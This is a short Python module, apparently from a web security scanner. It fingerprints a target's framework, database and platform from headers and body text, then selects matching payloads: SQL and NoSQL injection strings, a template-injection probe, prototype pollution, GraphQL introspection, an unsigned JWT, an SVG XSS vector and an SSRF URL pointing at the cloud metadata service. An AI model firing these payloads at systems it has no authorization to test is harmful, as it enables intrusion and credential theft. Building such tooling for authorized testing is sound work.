"""Tech-stack-contextualized payload selector (inspired by zakirkun/deep-eye)."""

from __future__ import annotations

from typing import Any

_STACK_PAYLOADS: list[dict[str, Any]] = [
    {"id": "sqli-1", "category": "sqli", "tags": {"sql", "python", "node", "java", "php"}, "payload": "' OR '1'='1"},
    {"id": "sqli-2", "category": "sqli", "tags": {"sql"}, "payload": "1' UNION SELECT NULL--"},
    {"id": "nosql-1", "category": "nosql", "tags": {"nosql", "node", "express", "python"}, "payload": '{"$ne": null}'},
    {"id": "ssti-jinja", "category": "ssti", "tags": {"python", "flask", "django", "fastapi"}, "payload": "{{7*7}}"},
    {"id": "proto-poll", "category": "prototype_pollution", "tags": {"node", "express", "javascript"}, "payload": '{"__proto__":{"polluted":true}}'},
    {"id": "graphql-intro", "category": "graphql", "tags": {"graphql"}, "payload": "{ __schema { types { name } } }"},
    {"id": "jwt-none", "category": "jwt", "tags": {"jwt"}, "payload": "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.e30."},
    {"id": "xss-1", "category": "xss", "tags": {"web", "html", "javascript"}, "payload": "<svg onload=alert(1)>"},
    {"id": "ssrf-1", "category": "ssrf", "tags": {"web", "api"}, "payload": "http://169.254.169.254/latest/meta-data/"},
]


def detect_tech_stack(
    *,
    headers: dict[str, str] | None = None,
    body: str = "",
    dependencies: list[str] | None = None,
) -> set[str]:
    """Infer target tech stack tags from HTTP headers, body, and dependency names."""
    stack: set[str] = {"web", "api"}
    hdrs = {k.lower(): v.lower() for k, v in (headers or {}).items()}
    hdr_blob = " ".join(f"{k}:{v}" for k, v in hdrs.items())
    blob = f"{hdr_blob} {body[:2000].lower()} {' '.join(dependencies or []).lower()}"

    markers = {
        "python": ["python", "werkzeug", "gunicorn", "uvicorn", "fastapi", "django", "flask"],
        "fastapi": ["fastapi", "uvicorn"],
        "django": ["django", "csrftoken"],
        "flask": ["flask", "werkzeug"],
        "node": ["express", "node.js", "x-powered-by: express", "mongoose", "next.js"],
        "express": ["express"],
        "nextjs": ["__next_data__", "x-nextjs", "next.js"],
        "javascript": ["javascript", "react", "next.js", "express", "node"],
        "java": ["java", "spring", "tomcat", "jsessionid"],
        "spring": ["x-application-context", "whitelabel error page", "spring"],
        "weblogic": ["weblogic", "oracle", "/console/login/loginform.jsp"],
        "php": ["php", "phpsessid", "laravel"],
        "wordpress": ["wp-content", "wp-includes", "wp-json", "wordpress"],
        "metabase": ["metabase", "x-metabase"],
        "nginx": ["nginx"],
        "cloudflare": ["cf-ray", "cloudflare"],
        "sql": ["sql", "postgres", "mysql", "sqlite", "sqlalchemy", "psycopg"],
        "nosql": ["mongo", "mongoose", "pymongo", "motor"],
        "graphql": ["graphql", "__schema", "apollo"],
        "jwt": ["bearer ", "jwt", "eyj"],
    }
    for tag, needles in markers.items():
        if any(n in blob for n in needles):
            stack.add(tag)
    return stack


def select_contextual_payloads(
    tech_stack: set[str],
    *,
    categories: list[str] | None = None,
    limit: int = 50,
) -> list[dict[str, Any]]:
    """Return payloads matching the detected tech stack (and optional category filter)."""
    cat_filter = {c.lower() for c in categories} if categories else None
    selected: list[dict[str, Any]] = []
    for entry in _STACK_PAYLOADS:
        if cat_filter and entry["category"].lower() not in cat_filter:
            continue
        if entry["tags"] & tech_stack:
            selected.append(entry)
        if len(selected) >= limit:
            break
    return selected
